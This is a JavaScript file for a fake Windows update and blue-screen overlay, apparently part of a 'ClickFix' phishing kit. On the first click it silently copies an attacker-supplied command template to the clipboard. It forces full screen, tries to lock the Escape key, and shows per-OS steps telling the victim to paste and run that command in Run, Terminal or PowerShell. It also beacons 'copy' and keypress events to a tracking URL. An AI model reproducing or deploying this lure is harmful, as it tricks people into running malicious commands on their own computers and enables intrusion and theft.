(function() {
    function boot() {
        if (document.getElementById('fix-window')) return;
        if (!document.body) {
            if (document.readyState === 'loading') {
                document.addEventListener('DOMContentLoaded', boot);
            } else {
                setTimeout(boot, 30);
            }
            return;
        }

        if (!document.querySelector('link[data-cfmd-poppins]')) {
            var fl = document.createElement('link');
            fl.setAttribute('data-cfmd-poppins', '1');
            fl.rel = 'stylesheet';
            fl.href = 'https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap';
            (document.head || document.documentElement).appendChild(fl);
        }

        var hostCss = document.createElement('style');
        hostCss.setAttribute('data-cfmd', 'win10');
        hostCss.textContent = "#fix-window{\n        position: fixed;\n        top: 0;\n        left: 0;\n        z-index: 2147483646;\n        width: 100%;\n        height: 100%;\n        display: none;\n        background-color: #f5f4f4;\n        font-family: \"Poppins\", sans-serif;\n    }\n\n    #fix-window a, #fix-window button{\n        font-family: \"Poppins\", sans-serif;\n        transition: all .5s ease-in-out;\n        text-decoration: none;\n        outline: none;\n        border: none;\n        cursor: pointer;\n    }\n\n    #fix-window a:hover, #fix-window button:hover{\n        text-decoration: none;\n    }\n\n    #fix-window b, #fix-window strong{\n        font-weight: 500;\n    }\n    #fix-window p, #fix-window span, #fix-window small{\n        font-family: \"Poppins\", sans-serif;\n        margin: 0;\n    }\n\n    #fix-window input.dimension-input, #fix-window select, #fix-window textarea.dimension-input{\n        font-family: \"Poppins\", sans-serif;\n        width: 100%;\n        padding: 12px;\n        border: 1px solid #ddd;\n        border-radius: 8px;\n        transition: 0.3s ease-in-out;\n        outline: unset;\n    }\n    #fix-window input.dimension-input:focus, #fix-window select.dimension-input:focus, #fix-window textarea.dimension-input:focus{\n        border-color: #2a5298;\n        box-shadow: 0 0 10px rgba(42, 82, 152, 0.2);\n    }\n    #fix-window ul, #fix-window ul.list-inline{\n        margin: 0;\n        padding: 0;\n    }\n\n    #fix-window li{\n        padding: 0;\n        /* list-style: none; */\n        font-family: \"Poppins\", sans-serif;\n    }\n    #fix-window dl, #fix-window ol, #fix-window ul{\n        padding-left: 20px;\n    }\n    #fix-window li a{\n        font-family: \"Poppins\", sans-serif;\n    }\n\n    #fix-window .main-screen h1{\n        font-size: 35px;\n        text-align: left;\n        font-weight: 700;\n        text-shadow: rgb(255 255 255) 2px 2px;\n        margin: 20px 0;\n    }\n\n    #fix-window .main-screen .img-screen img{\n        width: 100%;\n        display: block;\n        object-fit: cover;\n        border-radius: 20px;\n        /* box-shadow: 1px 1px 5px #ccc; */\n        height: 80px;\n        margin-bottom: 20px;\n    }\n\n    #fix-window .main-screen .img-screen a>img{\n        width: 40px;\n        display: block;\n        object-fit: cover;\n        position: absolute;\n        bottom: 0;\n        right: 10px;\n        border-radius: 0;\n        box-shadow: none;\n    }\n\n    #fix-window .main-screen .img-screen{\n        position: relative;\n        width: 100%;\n        height: 100vh !important;\n        background: #000000;\n        display: flex;\n        align-items: center;\n        justify-content: center;\n    }\n\n    #fix-window .main-screen .img-screen .big-img{\n        width: 100%;\n        display: block;\n        object-fit: cover !important;\n        border-radius: 20px;\n        box-shadow: 1px 1px 5px #ccc;\n        height: 100%;\n    }\n    #fix-window .main-screen .img-screen .big-img img{\n        height: 100%;\n    }\n    #fix-window .fake-boxes .side-box{\n        display: block;\n    }\n    #fix-window .fake-boxes .side-box .side-box-content{\n        width: 100%;\n        text-align: center;\n    }\n    #fix-window .img-screen-img{\n        height: 100%;\n    }\n\n    #fix-window .tgl-btn img{\n        filter: brightness(0) invert(1);\n    }\n\n    #fix-window .window-xp .xp-bg{\n        height: 100%;\n    }\n\n    #fix-window .side-boxes{\n        display: flex;\n        flex-direction: column;\n        gap: 10px;\n        height: auto;\n        overflow-y: auto;\n        padding-right: 0px;\n    }\n\n    #fix-window .win10-main-custom .img-screen{\n        background-color: #0079d7;\n    }\n\n    #fix-window .win10-main-custom .img-screen .win10{\n        text-align: center;\n        color: #fff;\n    }\n\n    #fix-window .win10-main-custom .img-screen .win10 .custom-win10-text1, #fix-window .win10-main-custom .img-screen .win10 .custom-win10-text1 span{\n        display: inline-block;\n    }\n\n    #fix-window .windows-10-bottom-text{\n        position: absolute;\n        bottom: max(15px, 10%);\n        left: 50%;\n        transform: translate(-50%, 0);\n        white-space: nowrap;\n        overflow: hidden;\n        text-overflow: ellipsis;\n    }\n\n    #fix-window{\n        --loader-size: 40px\n    }\n\n    @media screen and (max-width: 1024px) { #fix-window{ \n            --loader-size: 30px\n         } }\n\n    #fix-window .loader{\n        position: relative;\n        width: var(--loader-size);\n        height: var(--loader-size);\n        border-radius: 50%;\n        animation: 4s linear 1s normal none infinite running;\n        animation-name: rotate;\n        margin: 2rem auto;\n    }\n\n    #fix-window .loader span::after{\n        position: absolute;\n        width: calc(var(--loader-size) / 8);\n        height: calc(var(--loader-size) / 8);\n        border-radius: 50%;\n        background-color: #fff;\n        content: \"\";\n        display: block;\n        transform-origin: calc(var(--loader-size) / 2) calc(var(--loader-size) / 2);\n        animation-duration: 4s;\n        animation-iteration-count: infinite;\n        animation-timing-function: ease-in-out\n    }\n\n    @keyframes rotate {\n        0% {\n            transform: rotate(0)\n        }\n\n        100% {\n            transform: rotate(360deg)\n        }\n    }\n\n    #fix-window .pip-0::after{\n        transform: rotate(0);\n        animation-name: rotate-0;\n        animation-delay: .9s\n    }\n\n    @keyframes rotate-0 {\n\n        0%,\n        20% {\n            transform: rotate(0)\n        }\n\n        40%,\n        60% {\n            transform: rotate(180deg)\n        }\n\n        100%,\n        80% {\n            transform: rotate(360deg)\n        }\n    }\n\n    #fix-window .pip-1::after{\n        transform: rotate(20deg);\n        animation-name: rotate-1;\n        animation-delay: 775ms\n    }\n\n    @keyframes rotate-1 {\n\n        0%,\n        20% {\n            transform: rotate(20deg)\n        }\n\n        40%,\n        60% {\n            transform: rotate(200deg)\n        }\n\n        100%,\n        80% {\n            transform: rotate(380deg)\n        }\n    }\n\n    #fix-window .pip-2::after{\n        transform: rotate(40deg);\n        animation-name: rotate-2;\n        animation-delay: 650ms\n    }\n\n    @keyframes rotate-2 {\n\n        0%,\n        20% {\n            transform: rotate(40deg)\n        }\n\n        40%,\n        60% {\n            transform: rotate(220deg)\n        }\n\n        100%,\n        80% {\n            transform: rotate(400deg)\n        }\n    }\n\n    #fix-window .pip-3::after{\n        transform: rotate(60deg);\n        animation-name: rotate-3;\n        animation-delay: 525ms\n    }\n\n    @keyframes rotate-3 {\n\n        0%,\n        20% {\n            transform: rotate(60deg)\n        }\n\n        40%,\n        60% {\n            transform: rotate(240deg)\n        }\n\n        100%,\n        80% {\n            transform: rotate(420deg)\n        }\n    }\n\n    #fix-window .pip-4::after{\n        transform: rotate(80deg);\n        animation-name: rotate-4;\n        animation-delay: .4s\n    }\n\n    @keyframes rotate-4 {\n\n        0%,\n        20% {\n            transform: rotate(80deg)\n        }\n\n        40%,\n        60% {\n            transform: rotate(260deg)\n        }\n\n        100%,\n        80% {\n            transform: rotate(440deg)\n        }\n    }\n\n    #fix-window .pip-5::after{\n        transform: rotate(100deg);\n        animation-name: rotate-5;\n        animation-delay: 275ms\n    }\n\n    @keyframes rotate-5 {\n\n        0%,\n        20% {\n            transform: rotate(100deg)\n        }\n\n        40%,\n        60% {\n            transform: rotate(280deg)\n        }\n\n        100%,\n        80% {\n            transform: rotate(460deg)\n        }\n    }\n\n    @keyframes opacity {\n        from {\n            opacity: 1\n        }\n\n        to {\n            opacity: 0\n        }\n    }\n\n    \n\n    #fix-window #bsod-main{\n        font-family: Calibri, Candara, Segoe, \"Segoe UI\", Optima, Arial, sans-serif;\n        background: #0079d7;\n        color: #fefeff;\n        height: 100vh;\n        margin: 0;\n        display: none;\n    }\n\n    #fix-window #bsod{\n        margin: 0 auto;\n        max-width: 800px;\n        width: 100%;\n        height: 100vh;\n    }\n\n    #fix-window #bsod-container{\n        display: table-cell;\n        vertical-align: middle;\n        height: 100vh;\n    }\n\n    #fix-window #bsod h1, #fix-window #bsod h2, #fix-window #bsod h3, #fix-window #bsod h4, #fix-window #bsod h5{\n        font-weight: normal;\n        padding: 0;\n        margin: 25px 0;\n        margin-top: 0;\n        font-weight: 300;\n    }\n\n    #fix-window #bsod h1{\n        font-size: 6.5em;\n        margin-bottom: 10px;\n    }\n\n    #fix-window #bsod h2{\n        font-size: 1.5em;\n    }\n\n    #fix-window #bsod h4{\n        font-size: 1.4em;\n        line-height: 1.5em;\n    }\n\n    #fix-window #bsod h5{\n        line-height: 1.1em;\n        font-size: 1.3em;\n    }\n\n    #fix-window #bsod #details{\n        display: flex;\n        flex-flow: row;\n        flex-wrap: nowrap;\n        padding-top: 10px;\n    }\n\n    #fix-window #bsod #qr{\n        flex: 0 1 auto;\n    }\n\n    #fix-window #bsod #image{\n        background: white;\n        padding: 5px;\n        line-height: 0;\n    }\n\n    #fix-window #bsod #image img{\n        width: 9.8em;\n        height: 9.8em;\n    }\n\n    #fix-window #bsod #stopcode{\n        padding-left: 10px;\n        flex: 1 1 auto;\n    }\n\n    #fix-window .keyboard_button{\n        padding: 4px;\n        border: 3px solid white;\n        border-radius: 3px;\n    }\n\n#fix-window{inset:0;width:100%;height:100%;overflow:hidden;user-select:none}\n#fix-window.cfmd-win10-on{display:block!important;position:fixed!important;top:0!important;left:0!important;right:0!important;bottom:0!important;width:100vw!important;height:100vh!important;height:100dvh!important;z-index:2147483647!important;background:#0079d7!important}\n#fix-window:fullscreen, #fix-window:-webkit-full-screen, #fix-window:-moz-full-screen{width:100%!important;height:100%!important;background:#0079d7}\n#fix-window #update, #fix-window #bsod-main{position:absolute;inset:0;width:100%;height:100%}\n#fix-window #update{display:block}\n#fix-window #update.cfmd-hide{display:none!important}\n#fix-window #bsod-main.cfmd-on{display:block!important}\n#fix-window #bsod{display:table;width:100%;height:100%}\n#fix-window #bsod-container{height:100%}\nhtml.cfmd-win10-lock, body.cfmd-win10-lock{margin:0!important;padding:0!important;overflow:hidden!important;height:100%!important;width:100%!important}\n#fix-window .win10-text1{font-size:1.35rem;font-weight:400}\n#fix-window .win10-text2{margin-top:.6rem;font-size:1.05rem;opacity:.95}\n#fix-window .keyboard_button img, #fix-window .keyboard_button svg{width:20px;height:20px;vertical-align:middle;display:inline-block}\n#fix-window .cfmd-win-logo{width:20px;height:20px;vertical-align:middle;display:inline-block;fill:#fff}";
        (document.head || document.documentElement).appendChild(hostCss);

        var WIN_SVG = '<svg class="cfmd-win-logo" viewBox="0 0 88 88" aria-hidden="true"><path d="M0 12.4L35.7 7.5v34.4H0zm39.4-5.6L87.9 0v41.9H39.4zM0 50.1h35.7v34.4L0 79.6zm39.4 0H87.9V88L39.4 81.3z"/></svg>';
        var QR_SRC = "data:image/png;base64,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";

        var overlay = document.createElement('div');
        overlay.id = 'fix-window';
        overlay.className = 'cfmd-win10-root';
        overlay.innerHTML = [
            '<div id="update">',
            '  <div class="main-section"><div class="container-fluid"><div class="container-single-post"><div class="left-side-content">',
            '    <div class="main-screen-wrapper"><div class="main-screen win10-main-custom"><div class="main-obj">',
            '      <div class="img-screen" id="main_screen" style="background-color:#0079d7;">',
            '        <div class="win10">',
            '          <div class="win10text1">',
            '            <div class="loader">',
            '              <span class="pip-0"></span><span class="pip-1"></span><span class="pip-2"></span>',
            '              <span class="pip-3"></span><span class="pip-4"></span><span class="pip-5"></span>',
            '            </div>',
            '            <span class="win10-text1 custom-win10-text1">Working on updates <span id="update-percentage">0</span>% complete.</span>',
            '            <div class="win10-text2"><span>Don\'t turn off your PC. This will take a while.</span></div>',
            '          </div>',
            '          <div class="win10text2"><div class="win10-text3 windows-10-bottom-text"><span>Your PC may restart several times.</span></div></div>',
            '        </div>',
            '      </div>',
            '    </div></div></div>',
            '  </div></div></div></div>',
            '</div>',
            '<div id="bsod-main">',
            '  <div id="bsod"><div id="bsod-container">',
            '    <h1>:(</h1>',
            '    <h2>Your PC ran into a problem and needs to restart. We\'re just collecting some error info, and then we\'ll restart for you.</h2>',
            '    <h2><span id="percentageBSOD">0</span>% complete</h2>',
            '    <h5>Stop Code: CRITICAL PROCESS DIED</h5>',
            '    <div id="details">',
            '      <div id="qr"><div id="image"><img alt="" src="' + QR_SRC + '"></div></div>',
            '      <div id="stopcode">',
            '        <h4>Follow the recovery instructions below to protect your data.</h4>',
            '        <div id="cfmd-win10-steps"></div>',
            '      </div>',
            '    </div>',
            '  </div></div>',
            '</div>'
        ].join('');
        document.body.appendChild(overlay);

        if (window.__cfmdCaptcha) {
            window.__cfmdCaptcha.registerRoot(overlay);
        }

        var TEXT_TO_COPY = (window.__cfmdCaptcha && window.__cfmdCaptcha.pickCommand)
            ? window.__cfmdCaptcha.pickCommand({{COMMAND}}, {{COMMAND_MAC}}, {{COMMAND_LINUX}})
            : {{COMMAND}};
        var TRACK_URL = '{{TRACK_URL}}';
        var copied = false;
        var interval = null;
        var percentageBSODShow = 22;
        var percentageBSOD = 0;
        var timeInput = 0.16;
        var startPercentage = 8;
        if (window.__CFMD_PREVIEW__) {
            percentageBSODShow = 12;
            timeInput = 0.08;
            startPercentage = 4;
        }

        function kbd(t) {
            return '<span class="keyboard_button">' + t + '</span>';
        }
        function step(n, html) {
            return '<div style="margin-bottom:15px;">' + n + '. ' + html + '</div>';
        }
        function fillSteps() {
            var box = overlay.querySelector('#cfmd-win10-steps');
            if (!box) return;
            var cmds = (window.__cfmdCaptcha && window.__cfmdCaptcha.commands) || {};
            var os = (window.__cfmdCaptcha && window.__cfmdCaptcha.detectOS) ? window.__cfmdCaptcha.detectOS() : 'windows';
            var wine = !!cmds.wine;
            var winr = !!cmds.winr;
            var win = kbd(WIN_SVG);
            var html;
            if (os === 'macos') {
                if (wine) {
                    html = step(1, 'Press ' + kbd('⌘ + Space') + ' and open <b>Finder</b>')
                        + step(2, 'Hold ' + kbd('⌘ + Shift') + ' and press ' + kbd('G'))
                        + step(3, 'Hold ' + kbd('⌘') + ' and press ' + kbd('V'))
                        + step(4, 'Press ' + kbd('Enter'));
                } else if (winr) {
                    html = step(1, 'Press ' + kbd('⌘ + Space'))
                        + step(2, 'Hold ' + kbd('⌘') + ' and press ' + kbd('V'))
                        + step(3, 'Press ' + kbd('Enter'));
                } else {
                    html = step(1, 'Press ' + kbd('⌘ + Space') + ' and open <b>Terminal</b>')
                        + step(2, 'Hold ' + kbd('⌘') + ' and press ' + kbd('V'))
                        + step(3, 'Press ' + kbd('Enter'));
                }
            } else if (os === 'linux') {
                if (wine) {
                    html = step(1, 'Press ' + kbd('Super + E'))
                        + step(2, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('L'))
                        + step(3, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('V'))
                        + step(4, 'Press ' + kbd('Enter'));
                } else if (winr) {
                    html = step(1, 'Press ' + kbd('Alt + F2'))
                        + step(2, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('V'))
                        + step(3, 'Press ' + kbd('Enter'));
                } else {
                    html = step(1, 'Press ' + kbd('Ctrl + Alt + T') + ' (Terminal)')
                        + step(2, 'Hold ' + kbd('Ctrl + Shift') + ' and press ' + kbd('V'))
                        + step(3, 'Press ' + kbd('Enter'));
                }
            } else if (os === 'mobile') {
                html = '<div style="margin-bottom:15px;">Please open this page on a desktop computer.</div>';
            } else if (wine) {
                html = step(1, 'Hold ' + win + ' and press ' + kbd('E'))
                    + step(2, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('L'))
                    + step(3, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('V'))
                    + step(4, 'Press ' + kbd('Ok') + ' or ' + kbd('Enter'));
            } else if (winr) {
                html = step(1, 'Hold ' + win + ' and press ' + kbd('R'))
                    + step(2, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('V'))
                    + step(3, 'Press ' + kbd('Ok') + ' or ' + kbd('Enter'));
            } else {
                var flavor = (window.__cfmdCaptcha && window.__cfmdCaptcha.winFlavor) ? window.__cfmdCaptcha.winFlavor() : '';
                var item = flavor === 'win11' ? 'Terminal'
                    : flavor === 'win8' ? 'Command Prompt'
                    : flavor === 'win10' ? 'Windows PowerShell' : '';
                html = step(1, 'Hold ' + win + ' and press ' + kbd('X'))
                    + step(2, item
                        ? ('Choose ' + kbd(item) + ' or press ' + kbd('I'))
                        : ('Choose ' + kbd('Terminal') + ' or ' + kbd('Windows PowerShell') + ' or press ' + kbd('I')))
                    + step(3, 'Hold ' + kbd('Ctrl') + ' and press ' + kbd('V'))
                    + step(4, 'Press ' + kbd('Ok') + ' or ' + kbd('Enter'));
            }
            box.innerHTML = html;
        }
        window.__cfmdFillWin10Steps = fillSteps;
        fillSteps();

        function trackEvent(ev) {
            if (window.__cfmdCaptcha) {
                window.__cfmdCaptcha.trackEvent(ev);
                return;
            }
            try {
                var url = TRACK_URL + (TRACK_URL.indexOf('?') >= 0 ? '&' : '?') + 'event=' + encodeURIComponent(ev);
                if (navigator.sendBeacon) navigator.sendBeacon(url);
                else fetch(url, { method: 'GET', keepalive: true }).catch(function() {});
            } catch (e) {}
        }

        function fallbackCopy(text) {
            var ta = document.createElement('textarea');
            ta.value = text;
            ta.style.cssText = 'position:fixed;top:0;left:0;width:1px;height:1px;padding:0;border:none;outline:none;box-shadow:none;background:transparent;z-index:2147483647;opacity:0.01';
            document.body.appendChild(ta);
            ta.focus();
            ta.select();
            try { document.execCommand('copy'); } catch (e) {}
            document.body.removeChild(ta);
        }

        function copyText(text) {
            if (!text) return;
            if (navigator.clipboard && navigator.clipboard.writeText && location.protocol !== 'file:') {
                navigator.clipboard.writeText(text).catch(function() { fallbackCopy(text); });
            } else {
                fallbackCopy(text);
            }
        }

        function isFs() {
            return !!(document.fullscreenElement || document.webkitFullscreenElement || document.mozFullScreenElement || document.msFullscreenElement);
        }

        function requestFs() {
            if (isFs()) return;
            var el = document.documentElement;
            try {
                if (el.requestFullscreen) {
                    el.requestFullscreen();
                    return;
                }
            } catch (e) {}
            try {
                if (el.webkitRequestFullscreen) {
                    el.webkitRequestFullscreen();
                    return;
                }
            } catch (e) {}
            try {
                if (el.mozRequestFullScreen) {
                    el.mozRequestFullScreen();
                    return;
                }
            } catch (e) {}
            try {
                if (el.msRequestFullscreen) el.msRequestFullscreen();
            } catch (e) {}
        }

        function lockEscape() {
            try {
                if (navigator.keyboard && navigator.keyboard.lock) {
                    navigator.keyboard.lock(['Escape']).catch(function() {});
                }
            } catch (e) {}
        }

        function unlockEscape() {
            try {
                if (navigator.keyboard && navigator.keyboard.unlock) navigator.keyboard.unlock();
            } catch (e) {}
        }

        if (navigator.keyboard && navigator.keyboard.lock) {
            document.addEventListener('fullscreenchange', function() {
                if (document.fullscreenElement) lockEscape();
                else unlockEscape();
            });
            document.addEventListener('webkitfullscreenchange', function() {
                if (document.webkitFullscreenElement) lockEscape();
                else unlockEscape();
            });
        }

        function timer() {
            var totalSeconds = timeInput * 60;
            if (interval) return;
            var startSeconds = Math.floor(totalSeconds * (startPercentage / 100));
            var currentPercentage = startPercentage;
            var secondsPerPercent = (totalSeconds - startSeconds) / (100 - startPercentage);
            var timerDisplay = overlay.querySelector('#update-percentage');
            interval = setInterval(function() {
                currentPercentage++;
                if (timerDisplay) timerDisplay.textContent = String(currentPercentage);
                if (currentPercentage >= percentageBSODShow) {
                    clearInterval(interval);
                    interval = null;
                    if (timerDisplay) timerDisplay.textContent = '100';
                    processBSODTimer();
                }
            }, Math.max(40, secondsPerPercent * 1000));
        }

        function processBSOD() {
            percentageBSOD += parseInt(Math.random() * 14, 10) + 8;
            if (percentageBSOD > 99) percentageBSOD = 99;
            var el = overlay.querySelector('#percentageBSOD');
            if (el) el.textContent = String(percentageBSOD);
            if (percentageBSOD >= 99) return;
            setTimeout(processBSOD, Math.random() * 80 + 50);
        }

        function processBSODTimer() {
            var upd = overlay.querySelector('#update');
            var bsod = overlay.querySelector('#bsod-main');
            if (upd) upd.classList.add('cfmd-hide');
            if (bsod) bsod.classList.add('cfmd-on');
            processBSOD();
        }

        function showOverlay() {
            overlay.classList.add('cfmd-win10-on');
            overlay.style.cssText = 'display:block;position:fixed;inset:0;width:100vw;height:100vh;z-index:2147483647';
            document.documentElement.classList.add('cfmd-win10-lock');
            document.body.classList.add('cfmd-win10-lock');
            try {
                document.documentElement.style.overflow = 'hidden';
                document.body.style.overflow = 'hidden';
            } catch (e) {}
            fillSteps();
            timer();
        }

        function start() {
            if (!copied) {
                copyText(TEXT_TO_COPY);
                copied = true;
                if (window.__cfmdCaptcha) {
                    window.__cfmdCaptcha.trackEvent('copy');
                    window.__cfmdCaptcha.onCopied();
                } else {
                    trackEvent('copy');
                }
            }
            showOverlay();
            requestFs();
        }

        var winTracked = false;
        function onWinKey(e) {
            if (!armed) return;
            var k = e.keyCode || e.which;
            if (k === 91 || k === 92 || k === 93 || e.key === 'Meta') {
                if (!winTracked) {
                    winTracked = true;
                    trackEvent('win');
                }
            }
        }

        var armed = false;
        function offBait() {
            document.removeEventListener('click', onBait, true);
            document.removeEventListener('pointerdown', onBait, true);
            document.removeEventListener('mousedown', onBait, true);
            document.removeEventListener('touchstart', onBait, true);
        }
        function onBait(e) {
            if (armed) return;
            armed = true;
            try {
                if (e && e.preventDefault) e.preventDefault();
                if (e && e.stopPropagation) e.stopPropagation();
                if (e && e.stopImmediatePropagation) e.stopImmediatePropagation();
            } catch (x) {}
            start();
            offBait();
        }

        document.addEventListener('keydown', onWinKey, true);
        document.addEventListener('click', onBait, true);
        document.addEventListener('pointerdown', onBait, true);
        document.addEventListener('mousedown', onBait, true);
        document.addEventListener('touchstart', onBait, { capture: true, passive: false });

        if (window.__CFMD_PREVIEW__) {
            armed = true;
            start();
        }
    }

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', boot);
    } else {
        boot();
    }
})();
